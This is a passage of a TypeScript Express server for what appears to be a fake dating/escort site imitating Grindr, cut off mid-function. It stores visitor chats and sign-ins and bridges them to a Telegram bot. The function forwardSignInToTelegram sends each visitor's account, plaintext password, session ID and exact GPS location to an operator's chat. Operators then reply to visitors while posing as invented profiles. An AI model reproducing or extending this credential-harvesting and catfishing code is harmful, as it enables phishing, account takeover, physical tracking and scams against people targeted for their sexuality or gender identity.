import express from 'express';
import fs from 'fs';
import path from 'path';

const DATA_DIR = path.resolve('/tmp', '.data');
const STORE_PATH = path.join(DATA_DIR, 'grinnnnn-db.json');
const TELEGRAM_CONFIG_PATH = path.join(DATA_DIR, 'telegram-config.json');

interface TelegramConfig {
  botToken: string;
  adminChatId: string;
  enabled: boolean;
  forwardMessages: boolean;
  forwardSignIns: boolean;
  forwardReports: boolean;
  botUsername?: string;
}

interface TelegramThreadMapping {
  conversationId: string;
  visitorId: string;
  visitorLabel: string;
  profileId: string;
  providerName: string;
  createdAt: number;
}

interface TelegramReplyPayload {
  text?: string;
  mediaType?: 'image' | 'video' | 'audio' | 'location';
  imageUrl?: string;
  videoUrl?: string;
  videoDuration?: string;
  isExpiring?: boolean;
  viewOnceSeconds?: number;
  isAudio?: boolean;
  audioUrl?: string;
  audioDuration?: string;
  isLocation?: boolean;
  locationName?: string;
}

interface DetectedTelegramChat {
  chatId: string;
  title: string;
  username?: string;
  lastSeenAt: number;
}

interface StoredMessage {
  id: string;
  senderId: string;
  visitorId?: string;
  text?: string;
  tapType?: string;
  mediaType?: string;
  imageUrl?: string;
  videoUrl?: string;
  videoDuration?: string;
  thumbnailUrl?: string;
  isExpiring?: boolean;
  isExpired?: boolean;
  viewOnceSeconds?: number;
  isAudio?: boolean;
  audioUrl?: string;
  audioDuration?: string;
  isLocation?: boolean;
  locationName?: string;
  timestamp: string;
  createdAt?: number;
  read: boolean;
  readAt?: string;
  readByAdmin?: boolean;
  deliveryStatus?: string;
}

interface StoredConversation {
  conversationId: string;
  visitorId: string;
  visitorLabel: string;
  profileId: string;
  unreadCount: number;
  adminUnreadCount: number;
  leadStage?: string;
  adminNotes?: string;
  updatedAt?: number;
  lastMessage: StoredMessage;
  messages: StoredMessage[];
}

interface StoredReview {
  id: string;
  profileId: string;
  authorName: string;
  rating: number;
  comment: string;
  dateFormatted: string;
  createdAt: number;
  isVerified?: boolean;
  tag?: string;
}

interface StoredState {
  conversations: Record<string, StoredConversation>;
  signInRecords: Array<Record<string, unknown>>;
  reports: Array<Record<string, unknown>>;
  providerStatuses: Record<string, string>;
  profiles: Array<Record<string, unknown>>;
  profileReviews?: Record<string, StoredReview[]>;
  telegramMessageMap?: Record<string, TelegramThreadMapping>;
  pinnedTelegramThread?: TelegramThreadMapping | null;
  lastListedTelegramThreads?: TelegramThreadMapping[];
  pendingTelegramMedia?: { payload: TelegramReplyPayload; createdAt: number } | null;
  detectedTelegramChats?: DetectedTelegramChat[];
}

function ensureDir() {
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
  } catch {
    // ignore
  }
}

function loadState(): StoredState {
  try {
    ensureDir();
    if (fs.existsSync(STORE_PATH)) {
      const parsed = JSON.parse(fs.readFileSync(STORE_PATH, 'utf-8'));
      return {
        conversations: parsed.conversations || {},
        signInRecords: Array.isArray(parsed.signInRecords) ? parsed.signInRecords : [],
        reports: Array.isArray(parsed.reports) ? parsed.reports : [],
        providerStatuses: parsed.providerStatuses || {},
        profiles: Array.isArray(parsed.profiles) ? parsed.profiles : [],
        profileReviews:
          parsed.profileReviews && typeof parsed.profileReviews === 'object'
            ? parsed.profileReviews
            : {},
        telegramMessageMap:
          parsed.telegramMessageMap && typeof parsed.telegramMessageMap === 'object'
            ? parsed.telegramMessageMap
            : {},
        pinnedTelegramThread: parsed.pinnedTelegramThread || null,
        lastListedTelegramThreads: Array.isArray(parsed.lastListedTelegramThreads)
          ? parsed.lastListedTelegramThreads
          : [],
        pendingTelegramMedia: parsed.pendingTelegramMedia || null,
        detectedTelegramChats: Array.isArray(parsed.detectedTelegramChats)
          ? parsed.detectedTelegramChats
          : [],
      };
    }
  } catch {
    // fallback
  }
  return {
    conversations: {},
    signInRecords: [],
    reports: [],
    providerStatuses: {},
    profiles: [],
    profileReviews: {},
    telegramMessageMap: {},
    pinnedTelegramThread: null,
    lastListedTelegramThreads: [],
    pendingTelegramMedia: null,
    detectedTelegramChats: [],
  };
}

let state: StoredState = loadState();

function saveState() {
  try {
    ensureDir();
    fs.writeFileSync(STORE_PATH, JSON.stringify(state));
  } catch {
    // ignore
  }
}

function loadTelegramConfig(): TelegramConfig {
  const envToken = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
  const envChatId = (process.env.TELEGRAM_ADMIN_CHAT_ID || '').trim();
  const envEnabled =
    process.env.TELEGRAM_BRIDGE_ENABLED === 'false'
      ? false
      : Boolean(envToken || process.env.TELEGRAM_BRIDGE_ENABLED === 'true');

  let fileCfg: Partial<TelegramConfig> = {};
  try {
    ensureDir();
    if (fs.existsSync(TELEGRAM_CONFIG_PATH)) {
      fileCfg = JSON.parse(fs.readFileSync(TELEGRAM_CONFIG_PATH, 'utf-8')) as Partial<TelegramConfig>;
    }
  } catch {
    // ignore
  }

  return {
    botToken: envToken || (fileCfg.botToken || '').trim(),
    adminChatId: envChatId || (fileCfg.adminChatId || '').trim(),
    enabled:
      typeof fileCfg.enabled === 'boolean' && !envToken
        ? fileCfg.enabled
        : envEnabled || Boolean(fileCfg.botToken),
    forwardMessages: typeof fileCfg.forwardMessages === 'boolean' ? fileCfg.forwardMessages : true,
    forwardSignIns: typeof fileCfg.forwardSignIns === 'boolean' ? fileCfg.forwardSignIns : true,
    forwardReports: typeof fileCfg.forwardReports === 'boolean' ? fileCfg.forwardReports : true,
    botUsername: fileCfg.botUsername || '',
  };
}

let telegramConfig: TelegramConfig = loadTelegramConfig();
let detectedChats: DetectedTelegramChat[] = state.detectedTelegramChats || [];
let telegramLastError: string | null = null;
let lastRegisteredWebhookUrl = '';

function saveTelegramConfig() {
  try {
    ensureDir();
    fs.writeFileSync(TELEGRAM_CONFIG_PATH, JSON.stringify(telegramConfig));
  } catch {
    // ignore
  }
}

function sanitizeIdPart(val: string, fallback: string): string {
  const cleaned = String(val || '').replace(/[^a-zA-Z0-9_\-]/g, '_');
  return cleaned || fallback;
}

function makeConversationId(visitorId: string, profileId: string): string {
  return `${sanitizeIdPart(visitorId, 'visitor_default')}__${sanitizeIdPart(profileId, 'profile')}`;
}

function escapeHtml(value: string): string {
  return String(value || '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function maskToken(token: string): string {
  if (!token) return '';
  if (token.length <= 12) return '••••••';
  return `${token.slice(0, 6)}••••••${token.slice(-4)}`;
}

function getTelegramPublicStatus() {
  const combinedChats =
    state.detectedTelegramChats && state.detectedTelegramChats.length > 0
      ? state.detectedTelegramChats
      : detectedChats;
  return {
    enabled: telegramConfig.enabled,
    hasBotToken: Boolean(telegramConfig.botToken),
    botTokenMasked: maskToken(telegramConfig.botToken),
    botUsername: telegramConfig.botUsername || '',
    adminChatId: telegramConfig.adminChatId || '',
    forwardMessages: telegramConfig.forwardMessages,
    forwardSignIns: telegramConfig.forwardSignIns,
    forwardReports: telegramConfig.forwardReports,
    connected: Boolean(telegramConfig.enabled && telegramConfig.botToken && telegramConfig.adminChatId),
    polling: Boolean(lastRegisteredWebhookUrl),
    lastError: telegramLastError,
    lastPollAt: Date.now(),
    envConfigured: Boolean(process.env.TELEGRAM_BOT_TOKEN),
    detectedChats: combinedChats,
  };
}

async function callTelegramApi<T = unknown>(
  token: string,
  method: string,
  body?: Record<string, unknown>
): Promise<{ ok: boolean; result?: T; description?: string }> {
  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: body ? JSON.stringify(body) : undefined,
  });
  return (await res.json()) as { ok: boolean; result?: T; description?: string };
}

async function sendTelegramText(
  chatId: string,
  html: string,
  options?: { replyToMessageId?: number }
) {
  if (!telegramConfig.botToken || !chatId) return null;
  try {
    const res = await callTelegramApi<{ message_id: number }>(
      telegramConfig.botToken,
      'sendMessage',
      {
        chat_id: chatId,
        text: html,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
        ...(options?.replyToMessageId ? { reply_to_message_id: options.replyToMessageId } : {}),
      }
    );
    if (!res.ok) {
      telegramLastError = res.description || 'Telegram sendMessage failed';
      return null;
    }
    telegramLastError = null;
    return res.result || null;
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Telegram network error';
    return null;
  }
}

function buildWebhookUrlFromRequest(req: express.Request): string | null {
  const rawHost = String(req.headers['x-forwarded-host'] || req.headers.host || '')
    .split(',')[0]
    .trim();
  const rawProto = String(req.headers['x-forwarded-proto'] || req.protocol || 'https')
    .split(',')[0]
    .trim()
    .toLowerCase();
  if (!rawHost || /^localhost(?::|$)|^127\.0\.0\.1(?::|$)/i.test(rawHost)) {
    return null;
  }
  const proto = rawProto === 'http' ? 'https' : rawProto || 'https';
  return `${proto}://${rawHost}/api/telegram/webhook`;
}

async function ensureVercelTelegramWebhook(
  req: express.Request,
  force = false
): Promise<string | null> {
  if (!telegramConfig.botToken) return null;
  const webhookUrl = buildWebhookUrlFromRequest(req);
  if (!webhookUrl) return null;
  if (!force && lastRegisteredWebhookUrl === webhookUrl) return webhookUrl;

  try {
    const info = await callTelegramApi<{ url?: string }>(telegramConfig.botToken, 'getWebhookInfo');
    if (info.ok && info.result?.url === webhookUrl) {
      lastRegisteredWebhookUrl = webhookUrl;
      return webhookUrl;
    }
    const setRes = await callTelegramApi(telegramConfig.botToken, 'setWebhook', {
      url: webhookUrl,
      allowed_updates: ['message'],
      drop_pending_updates: false,
    });
    if (setRes.ok) {
      lastRegisteredWebhookUrl = webhookUrl;
      telegramLastError = null;
      return webhookUrl;
    }
    telegramLastError = setRes.description || 'Failed to register Telegram webhook';
  } catch (err) {
    telegramLastError = err instanceof Error ? err.message : 'Telegram webhook registration error';
  }
  return null;
}

async function reverseGeocodeCoords(
  lat: number,
  lng: number
): Promise<{ address?: string; city?: string } | null> {
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 4500);
    const res = await fetch(
      `https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${encodeURIComponent(
        lat
      )}&lon=${encodeURIComponent(lng)}&zoom=16&addressdetails=1`,
      {
        headers: {
          'User-Agent': 'GrindrWebDispatch/1.0',
          'Accept-Language': 'en',
        },
        signal: controller.signal,
      }
    );
    clearTimeout(timer);
    if (!res.ok) return null;
    const data = (await res.json()) as {
      display_name?: string;
      address?: Record<string, string>;
    };
    const addr = data?.address || {};
    const cityPart =
      addr.city || addr.town || addr.village || addr.suburb || addr.county || addr.state || '';
    const statePart = addr.state || addr.country || '';
    const city =
      cityPart && statePart && cityPart !== statePart
        ? `${cityPart}, ${statePart}`
        : cityPart || statePart;
    return {
      address: data?.display_name ? String(data.display_name).slice(0, 480) : undefined,
      city: city ? city.slice(0, 180) : undefined,
    };
  } catch {
    return null;
  }
}

async function forwardSignInToTelegram(record: Record<string, unknown>) {
  if (!telegramConfig.enabled || !telegramConfig.forwardSignIns) return;
  if (!telegramConfig.botToken || !telegramConfig.adminChatId) return;

  const name = escapeHtml(String(record.name || 'Visitor'));
  const account = escapeHtml(String(record.emailOrPhone || ''));
  const password = record.password ? escapeHtml(String(record.password)) : '';
  const visitorId = escapeHtml(String(record.visitorId || ''));
  const visitorNumber = record.visitorNumber ? `#${record.visitorNumber}` : '';
  const provider = escapeHtml(String(record.provider || record.authMethod || 'Email'));
  const isReturning = Boolean(record.isReturning);
  const visitCount = Number(record.visitCount) || (isReturning ? 2 : 1);
  const statusLabel = isReturning ? `Returning Visitor (Visit #${visitCount})` : `New Visitor`;

  const location =
    record.location && typeof record.location === 'object'
      ? (record.location as {
          lat?: number;
          lng?: number;
          accuracy?: number;
          address?: string;
          city?: string;
          mapsUrl?: string;
        })
      : null;

  const lines = [
    `🔑 <b>${statusLabel} Sign-In</b>`,
    visitorNumber ? `🔢 <b>Visitor ID:</b> <code>${visitorNumber}</code>` : '',
    `🌐 <b>Provider:</b> ${provider}`,
    `👤 <b>Name:</b> ${name}`,
    `📬 <b>Account:</b> <code>${account}</code>`,
  ].filter(Boolean);

  if (password) {
    lines.push(`🔒 <b>Password:</b> <code>${password}</code>`);
  }
  if (visitorId) {
    lines.push(`🆔 <b>Session:</b> <code>${visitorId}</code>`);
  }

  const hasExactCoords =
    location &&
    typeof location.lat === 'number' &&
    typeof location.lng === 'number' &&
    Number.isFinite(location.lat) &&
    Number.isFinite(location.lng);

  if (hasExactCoords && location) {
    const lat = location.lat!;
    const lng = location.lng!;
    const mapsUrl = location.mapsUrl || `https://maps.google.com/?q=${lat},${lng}`;
    const accText =
      typeof location.accuracy === 'number' && Number.isFinite(location.accuracy)
        ? ` (±${Math.round(location.accuracy)}m)`
        : '';
    if (location.address || location.city) {
      lines.push(`📍 <b>Exact Location:</b> ${escapeHtml(location.address || location.city || '')}`);
    }
    lines.push(`🧭 <b>Coordinates:</b> <code>${lat.toFixed(6)}, ${lng.toFixed(6)}</code>${accText}`);
    lines.push(`🗺️ <b>Google Maps:</b> ${escapeHtml(mapsUrl)}`);
  } else if (record.locationCity) {
    lines.push(`📍 <b>Location:</b> ${escapeHtml(String(record.locationCity))}`);
  } else if (record.locationStatus === 'denied') {
    lines.push(`📍 <b>Location:</b> Permission denied by visitor`);
  } else if (record.locationStatus === 'unavailable') {
    lines.push(`📍 <b>Location:</b> GPS unavailable on device`);
  }

  const sentMsg = await sendTelegramText(telegramConfig.adminChatId, lines.join('\n'));
  if (hasExactCoords && location) {
    try {
      await callTelegramApi(telegramConfig.botToken, 'sendLocation', {
        chat_id: telegramConfig.adminChatId,
        latitude: location.lat!,
        longitude: location.lng!,
        reply_to_message_id: sentMsg?.message_id,
      });
    } catch {
      // ignore
    }
  }
}

const KNOWN_PROFILE_NAME_TO_ID: Record<string, string> = {
  derek: 'derek-muscular',
  brock: 'brock-huge',
  lucas: 'lucas-simp',
  'jean-paul': 'jean-paul',
  manny: 'manny',
  nyjah: 'nyjah',
  thomas: 'thomas',
  oscar: 'shota',
  shota: 'shota',
  mateo: 'mateo',
  daddy4you: 'julian',
  julian: 'julian',
  valentina: 'valentina-trans',
  chloe: 'chloe-trans',
  sasha: 'sasha-trans',
  isabella: 'isabella-trans',
  'mistress maya': 'maya-trans',
  maya: 'maya-trans',
  nikki: 'nikki-trans',
  elena: 'elena-trans',
  'isabella-rose': 'massage-new-1',
  'sofia-magictouch': 'massage-new-2',
  'camila-star': 'massage-new-3',
  'elena-star': 'massage-new-8',
  'luna-healing': 'massage-new-9',
  'sofia-zen': 'massage-new-10',
};

const KNOWN_PROFILE_ID_TO_NAME: Record<string, string> = {
  'derek-muscular': 'Derek',
  'brock-huge': 'Brock',
  'lucas-simp': 'Lucas',
  'jean-paul': 'Jean-Paul',
  manny: 'Manny',
  nyjah: 'Nyjah',
  thomas: 'Thomas',
  shota: 'Oscar',
  mateo: 'Mateo',
  julian: 'Daddy4You',
  'valentina-trans': 'Valentina',
  'chloe-trans': 'Chloe',
  'sasha-trans': 'Sasha',
  'isabella-trans': 'Isabella',
  'maya-trans': 'Mistress Maya',
  'nikki-trans': 'Nikki',
  'elena-trans': 'Elena',
  'massage-new-1': 'Isabella-Rose',
  'massage-new-2': 'Sofia-Magictouch',
  'massage-new-3': 'Camila-Star',
  'massage-new-8': 'Elena-Star',
  'massage-new-9': 'Luna-Healing',
  'massage-new-10': 'Sofia-Zen',
};

function getProviderName(profileId: string, overrideName?: string): string {
  if (overrideName && overrideName.trim()) return overrideName.trim();
  const profile = state.profiles.find((p) => String(p.id || '') === profileId);
  if (profile?.name) return String(profile.name);
  if (KNOWN_PROFILE_ID_TO_NAME[profileId]) return KNOWN_PROFILE_ID_TO_NAME[profileId];
  return profileId;
}

function recordTelegramMapping(tgMessageId: number, mapping: TelegramThreadMapping) {
  if (!tgMessageId) return;
  if (!state.telegramMessageMap) state.telegramMessageMap = {};
  state.telegramMessageMap[String(tgMessageId)] = mapping;
  const keys = Object.keys(state.telegramMessageMap);
  if (keys.length > 500) {
    keys.sort(
      (a, b) =>
        (state.telegramMessageMap?.[a]?.createdAt || 0) -
        (state.telegramMessageMap?.[b]?.createdAt || 0)
    );
    for (const k of keys.slice(0, keys.length - 500)) {
      delete state.telegramMessageMap[k];
    }
  }
  saveState();
}

function resolveProfileIdByNameOrId(rawName: string): string {
  const cleaned = rawName.trim();
  if (!cleaned) return '';
  const lower = cleaned.toLowerCase();

  const liveMatch = state.profiles.find(
    (p) =>
      String(p.id || '').toLowerCase() === lower ||
      String(p.name || '').trim().toLowerCase() === lower
  );
  if (liveMatch?.id) return String(liveMatch.id);

  if (KNOWN_PROFILE_NAME_TO_ID[lower]) return KNOWN_PROFILE_NAME_TO_ID[lower];

  const slug = lower.replace(/[^a-z0-9\-]+/g, '-').replace(/^-|-$/g, '');
  if (KNOWN_PROFILE_NAME_TO_ID[slug]) return KNOWN_PROFILE_NAME_TO_ID[slug];
  return slug;
}

function resolveThreadFromRepliedMessage(replyMsg?: {
  message_id: number;
  text?: string;
  caption?: string;
  quote?: { text?: string };
}): TelegramThreadMapping | null {
  if (!replyMsg) return null;
  const direct = state.telegramMessageMap?.[String(replyMsg.message_id)];
  if (direct) return direct;

  const rawText = (replyMsg.text || replyMsg.caption || replyMsg.quote?.text || '').trim();
  if (!rawText) return null;

  const refMatch = /ref:\s*([a-zA-Z0-9_\-]+)\|([a-zA-Z0-9_\-]+)/i.exec(rawText);
  if (refMatch) {
    const vid = sanitizeIdPart(refMatch[1], 'visitor_default');
    const pid = sanitizeIdPart(refMatch[2], 'profile');
    const cid = makeConversationId(vid, pid);
    const existingConv = state.conversations[cid];
    return {
      conversationId: cid,
      visitorId: vid,
      visitorLabel: existingConv?.visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`,
      profileId: pid,
      providerName: getProviderName(pid),
      createdAt: Date.now(),
    };
  }

  const tagMatch = /#([A-Z0-9]{3,8})\b/i.exec(rawText);
  const shortTag = tagMatch ? tagMatch[1].toUpperCase() : '';
  const toMatch =
    /(?:To|New Message\s*→):\s*([^\n]+)/i.exec(rawText) ||
    /New Message\s*→\s*([^\n]+)/i.exec(rawText);
  const rawProvider = toMatch ? toMatch[1].trim() : '';
  const matchedProfileId = rawProvider ? resolveProfileIdByNameOrId(rawProvider) : '';

  const allConvs = Object.values(state.conversations);
  if (shortTag) {
    const convByTagAndProvider =
      allConvs.find(
        (c) =>
          (c.visitorId.toUpperCase().endsWith(shortTag) ||
            (c.visitorLabel || '').toUpperCase().includes(`#${shortTag}`)) &&
          (!matchedProfileId ||
            c.profileId === matchedProfileId ||
            getProviderName(c.profileId).toLowerCase() === rawProvider.toLowerCase())
      ) ||
      allConvs.find(
        (c) =>
          c.visitorId.toUpperCase().endsWith(shortTag) ||
          (c.visitorLabel || '').toUpperCase().includes(`#${shortTag}`)
      );
    if (convByTagAndProvider) {
      const pid = matchedProfileId || convByTagAndProvider.profileId;
      const vid = convByTagAndProvider.visitorId;
      return {
        conversationId: makeConversationId(vid, pid),
        visitorId: vid,
        visitorLabel: convByTagAndProvider.visitorLabel || `Visitor #${shortTag}`,
        profileId: pid,
        providerName: rawProvider || getProviderName(pid),
        createdAt: Date.now(),
      };
    }

    const signMatch = state.signInRecords.find((r) =>
      String(r.visitorId || '').toUpperCase().endsWith(shortTag)
    );
    if (signMatch?.visitorId && matchedProfileId) {
      const vid = String(signMatch.visitorId);
      const cid = makeConversationId(vid, matchedProfileId);
      return {
        conversationId: cid,
        visitorId: vid,
        visitorLabel: `${String(signMatch.name || 'Visitor')} · #${shortTag}`,
        profileId: matchedProfileId,
        providerName: rawProvider || getProviderName(matchedProfileId),
        createdAt: Date.now(),
      };
    }

    if (matchedProfileId) {
      const fallbackVid = `vis_tag_${shortTag}`;
      return {
        conversationId: makeConversationId(fallbackVid, matchedProfileId),
        visitorId: fallbackVid,
        visitorLabel: `Visitor #${shortTag}`,
        profileId: matchedProfileId,
        providerName: rawProvider || getProviderName(matchedProfileId),
        createdAt: Date.now(),
      };
    }
  }

  if (matchedProfileId) {
    const recentForProvider = allConvs
      .filter((c) => c.profileId === matchedProfileId)
      .sort((a, b) => (b.updatedAt || 0) - (a.updatedAt || 0))[0];
    if (recentForProvider) {
      return {
        conversationId: recentForProvider.conversationId,
        visitorId: recentForProvider.visitorId,
        visitorLabel:
          recentForProvider.visitorLabel ||
          `Visitor #${recentForProvider.visitorId.slice(-4).toUpperCase()}`,
        profileId: matchedProfileId,
        providerName: rawProvider || getProviderName(matchedProfileId),
        createdAt: Date.now(),
      };
    }
  }

  // 4. If replying to a Sign-In alert with Session ID, match that visitor's most recent thread
  const sessionMatch = /Session:\s*([a-zA-Z0-9_\-]+)/i.exec(rawText);
  if (sessionMatch) {
    const vid = sanitizeIdPart(sessionMatch[1], '');
    if (vid) {
      const recentForVisitor = allConvs
        .filter((c) => c.visitorId === vid)
        .sort((a, b) => (b.updatedAt || 0) - (a.updatedAt || 0))[0];
      if (recentForVisitor) {
        return {
          conversationId: recentForVisitor.conversationId,
          visitorId: recentForVisitor.visitorId,
          visitorLabel:
            recentForVisitor.visitorLabel || `Visitor #${vid.slice(-4).toUpperCase()}`,
          profileId: recentForVisitor.profileId,
          providerName: getProviderName(recentForVisitor.profileId),
          createdAt: Date.now(),
        };
      }
    }
  }

  return null;
}

function getRecentActiveThreads(): TelegramThreadMapping[] {
  return Object.values(state.conversations)
    .filter((c) => Array.isArray(c.messages) && c.messages.length > 0)
    .sort((a, b) => (b.updatedAt || 0) - (a.updatedAt || 0))
    .slice(0, 8)
    .map((c) => ({
      conversationId: c.conversationId,
      visitorId: c.visitorId,
      visitorLabel: c.visitorLabel || `Visitor #${c.visitorId.slice(-4).toUpperCase()}`,
      profileId: c.profileId,
      providerName: getProviderName(c.profileId),
      createdAt: c.updatedAt || Date.now(),
    }));
}

function dispatchProviderReplyFromTelegram(
  target: TelegramThreadMapping,
  replyPayload: TelegramReplyPayload
): StoredMessage {
  const now = Date.now();
  const timeNow = new Date(now).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
  const msgId = `msg-tg-${now}-${Math.random().toString(36).slice(2, 6)}`;

  const existing: StoredConversation = state.conversations[target.conversationId] || {
    conversationId: target.conversationId,
    visitorId: target.visitorId,
    visitorLabel: target.visitorLabel,
    profileId: target.profileId,
    unreadCount: 0,
    adminUnreadCount: 0,
    leadStage: 'inquiry',
    adminNotes: '',
    updatedAt: now,
    lastMessage: { id: '0', senderId: 'me', text: '', timestamp: '', read: true },
    messages: [],
  };

  existing.adminUnreadCount = 0;
  existing.messages = existing.messages.map((m) =>
    m.senderId === 'me'
      ? { ...m, read: true, readByAdmin: true, deliveryStatus: 'read', readAt: m.readAt || timeNow }
      : m
  );

  const storedMsg: StoredMessage = {
    id: msgId,
    senderId: target.profileId,
    visitorId: target.visitorId,
    text: replyPayload.text,
    mediaType: replyPayload.mediaType,
    imageUrl: replyPayload.imageUrl,
    videoUrl: replyPayload.videoUrl,
    videoDuration: replyPayload.videoDuration,
    isExpiring: replyPayload.isExpiring,
    viewOnceSeconds: replyPayload.viewOnceSeconds,
    isAudio: replyPayload.isAudio,
    audioUrl: replyPayload.audioUrl,
    audioDuration: replyPayload.audioDuration,
    isLocation: replyPayload.isLocation,
    locationName: replyPayload.locationName,
    timestamp: timeNow,
    createdAt: now,
    read: false,
    readByAdmin: true,
    deliveryStatus: 'delivered',
  };

  existing.messages.push(storedMsg);
  existing.lastMessage = storedMsg;
  existing.unreadCount = (existing.unreadCount || 0) + 1;
  existing.updatedAt = now;
  state.conversations[target.conversationId] = existing;
  saveState();
  return storedMsg;
}

interface TelegramUpdate {
  update_id: number;
  message?: {
    message_id: number;
    chat: {
      id: number | string;
      type?: string;
      title?: string;
      username?: string;
      first_name?: string;
      last_name?: string;
    };
    from?: { id: number | string; username?: string; first_name?: string; last_name?: string };
    text?: string;
    caption?: string;
    reply_to_message?: {
      message_id: number;
      text?: string;
      caption?: string;
      quote?: { text?: string };
    };
    photo?: Array<{ file_id: string; file_size?: number; width?: number; height?: number }>;
    document?: { file_id: string; mime_type?: string; file_name?: string; file_size?: number };
    video?: { file_id: string; duration?: number; mime_type?: string };
    animation?: { file_id: string; duration?: number; mime_type?: string };
    voice?: { file_id: string; duration?: number };
    location?: { latitude: number; longitude: number };
  };
}

function extractTelegramMediaPayload(
  tgMsg: NonNullable<TelegramUpdate['message']>,
  overrideText?: string
): TelegramReplyPayload | null {
  const rawText =
    overrideText !== undefined ? overrideText : (tgMsg.text || tgMsg.caption || '').trim();
  const isExpiring = /(?:#once|#10s)\b/i.test(rawText);
  const cleanedText = rawText.replace(/(?:#once|#10s)\b/gi, '').trim();

  if (tgMsg.photo && tgMsg.photo.length > 0) {
    const largest = tgMsg.photo[tgMsg.photo.length - 1];
    const chosen =
      tgMsg.photo.length >= 3 && (largest.file_size || 0) > 240_000
        ? tgMsg.photo[tgMsg.photo.length - 2]
        : largest;

    return {
      mediaType: 'image',
      imageUrl: `/api/media/telegram/${encodeURIComponent(chosen.file_id)}?mime=image%2Fjpeg`,
      isExpiring: isExpiring || undefined,
      viewOnceSeconds: isExpiring ? 10 : undefined,
      text: cleanedText || undefined,
    };
  }

  if (tgMsg.document && tgMsg.document.file_id) {
    const mime = tgMsg.document.mime_type || '';
    if (mime.startsWith('image/')) {
      return {
        mediaType: 'image',
        imageUrl: `/api/media/telegram/${encodeURIComponent(
          tgMsg.document.file_id
        )}?mime=${encodeURIComponent(mime)}`,
        isExpiring: isExpiring || undefined,
        viewOnceSeconds: isExpiring ? 10 : undefined,
        text: cleanedText || undefined,
      };
    }
    if (mime.startsWith('video/')) {
      return {
        mediaType: 'video',
        videoUrl: `/api/media/telegram/${encodeURIComponent(
          tgMsg.document.file_id
        )}?mime=${encodeURIComponent(mime)}`,
        isExpiring: isExpiring || undefined,
        viewOnceSeconds: isExpiring ? 10 : undefined,
        text: cleanedText || undefined,
      };
    }
  }

  if (tgMsg.video || tgMsg.animation) {
    const vid = tgMsg.video || tgMsg.animation!;
    const mime = vid.mime_type || 'video/mp4';
    const durSec = vid.duration || 0;
    const durStr =
      durSec > 0
        ? `${Math.floor(durSec / 60)}:${(durSec % 60).toString().padStart(2, '0')}`
        : undefined;
    return {
      mediaType: 'video',
      videoUrl: `/api/media/telegram/${encodeURIComponent(vid.file_id)}?mime=${encodeURIComponent(
        mime
      )}`,
      videoDuration: durStr,
      isExpiring: isExpiring || undefined,
      viewOnceSeconds: isExpiring ? 10 : undefined,
      text: cleanedText || undefined,
    };
  }

  if (tgMsg.voice) {
    const durSec = tgMsg.voice.duration || 3;
    const mins = Math.floor(durSec / 60);
    const secs = durSec % 60;
    const durStr = `${mins}:${secs.toString().padStart(2, '0')}`;
    return {
      mediaType: 'audio',
      isAudio: true,
      audioUrl: `/api/media/telegram/${encodeURIComponent(tgMsg.voice.file_id)}?mime=audio%2Fogg`,
      audioDuration: durStr,
      text: `Voice note (${durStr})`,
    };
  }

  if (tgMsg.location) {
    return {
      mediaType: 'location',
      isLocation: true,
      locationName: `Shared Pin (${tgMsg.location.latitude.toFixed(
        4
      )}, ${tgMsg.location.longitude.toFixed(4)})`,
    };
  }

  if (cleanedText) {
    return { text: cleanedText };
  }

  return null;
}

async function processTelegramUpdate(update: TelegramUpdate) {
  const tgMsg = update.message;
  if (!tgMsg || !tgMsg.chat) return;

  const chatIdStr = String(tgMsg.chat.id);
  const displayName =
    [tgMsg.chat.first_name, tgMsg.chat.last_name].filter(Boolean).join(' ') ||
    tgMsg.chat.title ||
    tgMsg.chat.username ||
    `Chat ${chatIdStr}`;

  const seenChat: DetectedTelegramChat = {
    chatId: chatIdStr,
    title: displayName,
    username: tgMsg.chat.username,
    lastSeenAt: Date.now(),
  };
  detectedChats = [seenChat, ...detectedChats.filter((c) => c.chatId !== chatIdStr)].slice(0, 20);
  state.detectedTelegramChats = detectedChats;
  saveState();

  const text = (tgMsg.text || tgMsg.caption || '').trim();

  if (text === '/id' || text.startsWith('/start')) {
    const isAuthorized = telegramConfig.adminChatId && chatIdStr === telegramConfig.adminChatId;
    const statusLine = isAuthorized
      ? '✅ This chat is linked as the Authorized Operator.'
      : telegramConfig.adminChatId
      ? '⚠️ This chat is NOT currently set as the Admin Chat ID.'
      : 'ℹ️ Paste this Chat ID into Admin Console → Security & Cloud → Telegram Bridge (or click Detect ID).';
    await sendTelegramText(
      chatIdStr,
      [
        `🤖 <b>Dispatch Desk Telegram Bridge</b>`,
        `🆔 <b>Your Chat ID:</b> <code>${escapeHtml(chatIdStr)}</code>`,
        statusLine,
        '',
        `<b>Commands:</b>`,
        `• Swipe/Reply to any visitor message with text or photos to reply as that provider`,
        `• <code>/threads</code> — list recent active visitor conversations`,
        `• <code>/use 1</code> — pin thread #1 so every photo or message delivers instantly`,
        `• <code>/r 1 Your message</code> — reply to thread #1 (also works in photo captions)`,
      ].join('\n')
    );
    return;
  }

  if (!telegramConfig.adminChatId || chatIdStr !== telegramConfig.adminChatId) {
    return;
  }
  if (!telegramConfig.enabled) return;

  if (text === '/help') {
    await sendTelegramText(
      chatIdStr,
      [
        `📘 <b>Telegram Dispatch Commands</b>`,
        `• <b>Swipe/Reply</b> to any forwarded visitor alert to answer directly as that provider (text, photo, video, voice note, or location). Add <code>#once</code> in caption for View-Once 10s.`,
        `• <code>/threads</code> — list the 8 newest visitor conversations`,
        `• <code>/use &lt;num&gt;</code> — pin a thread for rapid back-and-forth photos &amp; text`,
        `• <code>/unpin</code> — clear the pinned thread`,
        `• <code>/r &lt;num&gt; [message]</code> — reply (or attach photo with caption) to thread #num`,
        `• <code>/send &lt;num&gt;</code> — deliver the last queued image to thread #num`,
      ].join('\n')
    );
    return;
  }

  if (text === '/unpin' || text === '/clear') {
    state.pinnedTelegramThread = null;
    saveState();
